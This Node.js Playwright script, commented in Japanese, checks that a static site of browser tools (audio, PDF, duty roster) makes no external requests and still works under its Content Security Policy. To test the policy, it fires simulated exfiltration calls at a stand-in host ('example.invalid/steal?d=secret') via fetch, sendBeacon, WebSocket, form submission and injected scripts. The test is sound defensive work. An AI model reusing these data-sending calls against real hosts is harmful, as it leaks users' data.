#!/usr/bin/env node
// 実際のブラウザ（Chrome）で、公開物が「外へ通信しない」ことと「ちゃんと動く」ことを確かめる。
//   node scripts/verify-pages.mjs [--dir _site]
// 1) すべてのページを開き、同一オリジン以外への通信・CSP 違反・JS エラー・404 がないこと
// 2) CSP が本当に効いていること（外部への fetch / 画像 / WebSocket / フォーム送信 / 外部スクリプトを試して、止まること）
// 3) 各ツールの主要な操作（ファイルを読み込み、書き出す）が CSP のもとでも動くこと
// 必要なもの: npm install（playwright-core）と、インストール済みの Chrome（CHROME_PATH で指定可）
import http from 'node:http';
import { createRequire } from 'node:module';
import { readFileSync, writeFileSync, mkdtempSync, readdirSync, statSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, extname, relative, sep, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const dirArg = process.argv.indexOf('--dir');
const DIR = resolve(ROOT, dirArg > 0 ? process.argv[dirArg + 1] : '.');
// 同梱の pdf-lib（UMD）を、テスト用の PDF 作成と出力検証に使う。package.json が type=module のため .cjs にコピーして読む
const cjs = join(mkdtempSync(join(tmpdir(), 'pdflib-')), 'pdf-lib.cjs');
writeFileSync(cjs, readFileSync(join(ROOT, 'common/lib/pdf-lib/pdf-lib.min.js')));
const { PDFDocument } = createRequire(import.meta.url)(cjs);

// ---------- 静的サーバ（127.0.0.1 のみ） ----------
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.css': 'text/css', '.txt': 'text/plain; charset=utf-8', '.wasm': 'application/wasm', '.json': 'application/json' };
const server = http.createServer((req, res) => {
  const path = join(DIR, decodeURIComponent(new URL(req.url, 'http://x').pathname));
  if (!path.startsWith(DIR) || !existsSync(path)) { res.writeHead(404).end('not found'); return; }
  const file = statSync(path).isDirectory() ? join(path, 'index.html') : path;
  if (!existsSync(file)) { res.writeHead(404).end('not found'); return; }
  res.writeHead(200, { 'content-type': MIME[extname(file)] ?? 'application/octet-stream' }).end(readFileSync(file));
});
await new Promise((r) => server.listen(0, '127.0.0.1', r));
const BASE = `http://127.0.0.1:${server.address().port}`;

// ---------- ブラウザ ----------
const candidates = [process.env.CHROME_PATH, '/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/opt/google/chrome/chrome', '/usr/bin/chromium', '/usr/bin/chromium-browser'].filter(Boolean);
const executablePath = candidates.find((p) => existsSync(p));
const browser = await chromium.launch(executablePath ? { executablePath } : { channel: 'chrome' });

let failures = 0;
const ok = (msg) => console.log(`  ok   ${msg}`);
const ng = (msg) => { failures++; console.log(`  FAIL ${msg}`); };

async function open(url) {
  const ctx = await browser.newContext({ acceptDownloads: true });
  const rep = { external: [], csp: [], errors: [], bad: [] };
  // 同一オリジン・data:・blob: 以外は、通信させずに記録だけ残す
  await ctx.route('**/*', (route) => {
    const u = route.request().url();
    if (u.startsWith(BASE) || /^(data|blob|about):/.test(u)) return route.continue();
    rep.external.push(u);
    return route.abort();
  });
  const page = await ctx.newPage();
  await page.addInitScript(() => {
    window.__csp = [];
    document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(`${e.violatedDirective} ${e.blockedURI}`), true);
  });
  page.on('pageerror', (e) => rep.errors.push(`pageerror: ${e.message}`));
  page.on('console', (m) => { if (m.type() === 'error') rep.errors.push(`console: ${m.text()}`); });
  page.on('response', (r) => { if (r.status() >= 400) rep.bad.push(`${r.status()} ${r.url()}`); });
  await page.goto(url, { waitUntil: 'load' });
  const finish = async () => {
    rep.csp.push(...(await page.evaluate(() => window.__csp)));
    return rep;
  };
  return { page, ctx, rep, finish };
}
function judge(label, rep) {
  const all = [...rep.external.map((x) => `外部通信 ${x}`), ...rep.csp.map((x) => `CSP違反 ${x}`), ...rep.errors, ...rep.bad];
  if (all.length) { ng(label); all.forEach((x) => console.log(`         ${x}`)); } else ok(label);
}

// ---------- 1) すべてのページを開く ----------
function walk(dir, out = []) {
  for (const n of readdirSync(dir)) {
    if (['node_modules', '.git'].includes(n)) continue;
    const p = join(dir, n);
    statSync(p).isDirectory() ? walk(p, out) : out.push(p);
  }
  return out;
}
const pages = walk(DIR).filter((f) => f.endsWith('.html')).map((f) => '/' + relative(DIR, f).split(sep).join('/'));
console.log(`\n[1] 全ページを開く（${DIR}）`);
for (const p of pages) {
  const { page, ctx, finish } = await open(BASE + p);
  await page.waitForTimeout(300);
  judge(p, await finish());
  await ctx.close();
}

// ---------- 2) CSP が本当に外部通信を止めるか ----------
console.log('\n[2] CSP が外部への送信を止めること（入口ページ上で攻撃的な操作を試す）');
{
  const { page, ctx, rep, finish } = await open(BASE + '/index.html');
  // WebSocket や sendBeacon は、遮断されても呼び出し自体は例外にならない。
  // そこで「その操作の直後に CSP 違反イベントが出たか」で、止まったかどうかを判定する。
  const results = await page.evaluate(async () => {
    const out = {};
    const ext = 'https://example.invalid/steal?d=secret';
    const attempt = async (name, fn) => {
      const seen = [];
      const on = (e) => seen.push(e.violatedDirective);
      document.addEventListener('securitypolicyviolation', on, true);
      try { await Promise.race([Promise.resolve(fn()).catch(() => {}), new Promise((r) => setTimeout(r, 300))]); } catch (e) { /* 例外も遮断の一種 */ }
      await new Promise((r) => setTimeout(r, 200));
      document.removeEventListener('securitypolicyviolation', on, true);
      out[name] = seen;
    };
    await attempt('外部への fetch', () => fetch(ext));
    await attempt('同じサイトへの fetch', () => fetch('/index.html'));
    await attempt('XMLHttpRequest', () => { const x = new XMLHttpRequest(); x.open('GET', ext); x.send(); });
    await attempt('WebSocket', () => { new WebSocket('wss://example.invalid/'); });
    await attempt('sendBeacon', () => navigator.sendBeacon(ext, 'secret'));
    await attempt('外部の画像', () => { new Image().src = ext + '.png'; });
    await attempt('外部のスクリプト', () => { const s = document.createElement('script'); s.src = ext + '.js'; document.head.appendChild(s); });
    await attempt('インラインのスクリプト', () => { const s = document.createElement('script'); s.textContent = 'window.__ran = true'; document.head.appendChild(s); });
    await attempt('インラインの style 属性', () => { const d = document.createElement('div'); d.setAttribute('style', 'background:url(https://example.invalid/x.png)'); document.body.appendChild(d); });
    await attempt('外部URLへのフォーム送信', () => { const f = document.createElement('form'); f.action = ext; f.method = 'post'; document.body.appendChild(f); f.requestSubmit(); });
    await attempt('外部の CSS', () => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = ext + '.css'; document.head.appendChild(l); });
    return out;
  });
  await finish();
  const notBlocked = [];
  for (const [name, seen] of Object.entries(results)) {
    console.log(`       ${name}: ${seen.length ? '遮断（' + seen[0] + '）' : '遮断されなかった'}`);
    if (!seen.length) notBlocked.push(name);
  }
  rep.external.length === 0 ? ok('外部オリジンへのリクエストは1件も発生しなかった（ブラウザが送信前に遮断）') : ng(`外部へのリクエストが発生: ${rep.external.join(', ')}`);
  notBlocked.length === 0 ? ok(`試した ${Object.keys(results).length} 種の操作は、すべて CSP が遮断した`) : ng(`遮断されなかった操作: ${notBlocked.join(', ')}`);
  await ctx.close();
}

// ---------- 3) 主要な操作が CSP のもとでも動くか ----------
console.log('\n[3] 主要な操作（読み込み → 処理 → 書き出し）');
const has = (tool) => existsSync(join(DIR, tool, 'index.html'));
const tmp = (name, buffer, mimeType) => ({ name, mimeType, buffer: Buffer.from(buffer) });
async function makePdf(pageCount) {
  const d = await PDFDocument.create();
  for (let i = 0; i < pageCount; i++) d.addPage([300, 400]).drawRectangle({ x: 20, y: 20, width: 100, height: 60 });
  return await d.save();
}
function makeWav(seconds = 1, rate = 8000) {
  const n = seconds * rate; const b = Buffer.alloc(44 + n * 2);
  b.write('RIFF', 0); b.writeUInt32LE(36 + n * 2, 4); b.write('WAVEfmt ', 8); b.writeUInt32LE(16, 16); b.writeUInt16LE(1, 20); b.writeUInt16LE(1, 22);
  b.writeUInt32LE(rate, 24); b.writeUInt32LE(rate * 2, 28); b.writeUInt16LE(2, 32); b.writeUInt16LE(16, 34); b.write('data', 36); b.writeUInt32LE(n * 2, 40);
  for (let i = 0; i < n; i++) b.writeInt16LE(Math.round(Math.sin(i / 8) * 12000), 44 + i * 2);
  return b;
}
async function download(page, selector) {
  const [dl] = await Promise.all([page.waitForEvent('download', { timeout: 15000 }), page.click(selector)]);
  const path = await dl.path();
  return { name: dl.suggestedFilename(), data: readFileSync(path) };
}
async function scenario(label, tool, fn) {
  if (!has(tool)) { console.log(`  skip ${label}（${tool}/ は公開物に含まれていません）`); return; }
  const { page, ctx, finish } = await open(`${BASE}/${tool}/index.html`);
  try { await fn(page); const rep = await finish(); judge(label, rep); }
  catch (e) { ng(`${label}: ${e.message.split('\n')[0]}`); }
  await ctx.close();
}

await scenario('音声 切り取り・結合: 読み込み → 書き出し → 再生要素が blob を読める', 'audio-cut-join', async (page) => {
  await page.setInputFiles('#file', tmp('sample.wav', makeWav(), 'audio/wav'));
  await page.waitForFunction(() => !document.querySelector('#bExport').disabled, null, { timeout: 15000 });
  await page.click('#bExport');
  await page.waitForSelector('#result a.dl', { timeout: 30000 });
  await page.waitForFunction(() => { const a = document.querySelector('#result audio'); return a && a.readyState >= 1; }, null, { timeout: 10000 });
});

await scenario('MP4→MP3: 読み込み → 変換 → 保存', 'mp4-to-mp3', async (page) => {
  await page.setInputFiles('#file', tmp('sample.wav', makeWav(), 'audio/wav'));
  await page.waitForFunction(() => !document.querySelector('#run').disabled);
  await page.click('#run');
  await page.waitForSelector('#list a.dl', { timeout: 30000 });
  const { data } = await download(page, '#list a.dl');
  if (data.length < 100) throw new Error('MP3 が空');
});

await scenario('PDFツール: 結合・分割・画像→PDF', 'pdf-tools', async (page) => {
  await page.setInputFiles('#merge-files', [tmp('a.pdf', await makePdf(2), 'application/pdf'), tmp('b.pdf', await makePdf(3), 'application/pdf')]);
  let { data } = await download(page, '#merge-button');
  let n = (await PDFDocument.load(data)).getPageCount();
  if (n !== 5) throw new Error(`結合後のページ数が ${n}（期待 5）`);
  await page.setInputFiles('#split-file', tmp('c.pdf', await makePdf(4), 'application/pdf'));
  await page.fill('#split-pages', '2-3');
  ({ data } = await download(page, '#split-button'));
  n = (await PDFDocument.load(data)).getPageCount();
  if (n !== 2) throw new Error(`分割後のページ数が ${n}（期待 2）`);
  const png = await page.evaluate(async () => { const c = document.createElement('canvas'); c.width = c.height = 20; c.getContext('2d').fillRect(0, 0, 20, 20); return (await new Promise((r) => c.toBlob(r))).arrayBuffer().then((b) => Array.from(new Uint8Array(b))); });
  await page.setInputFiles('#image-files', tmp('x.png', Buffer.from(png), 'image/png'));
  ({ data } = await download(page, '#image-button'));
  if (!data.subarray(0, 4).equals(Buffer.from('%PDF'))) throw new Error('画像→PDF の出力が PDF ではない');
});

await scenario('PDF書き込みビューアー: 読み込み（PDF.js ワーカー）→ 保存', 'pdf-annotator', async (page) => {
  await page.setInputFiles('#pdfFileInput', tmp('a.pdf', await makePdf(2), 'application/pdf'));
  await page.waitForSelector('canvas', { timeout: 15000 });
  await page.waitForTimeout(500);
  const { data } = await download(page, '#savePdfButton');
  if (!data.subarray(0, 4).equals(Buffer.from('%PDF'))) throw new Error('保存した PDF が不正');
});

await scenario('窓口受付当番表: サンプル職員 → 自動作成 → CSV 出力', 'window-duty-app', async (page) => {
  await page.click('.staff-details > summary');
  await page.click('#sampleBtn');
  await page.click('#generateBtn');
  await page.waitForFunction(() => document.querySelectorAll('#scheduleTableBody tr:not(:has(.empty-cell))').length > 3, null, { timeout: 15000 });
  const { data } = await download(page, '#csvBtn');
  if (data.length < 50) throw new Error('CSV が空');
});

await browser.close();
server.close();
console.log(failures ? `\n結果: ${failures} 件の失敗` : '\n結果: すべて合格');
process.exit(failures ? 1 : 0);
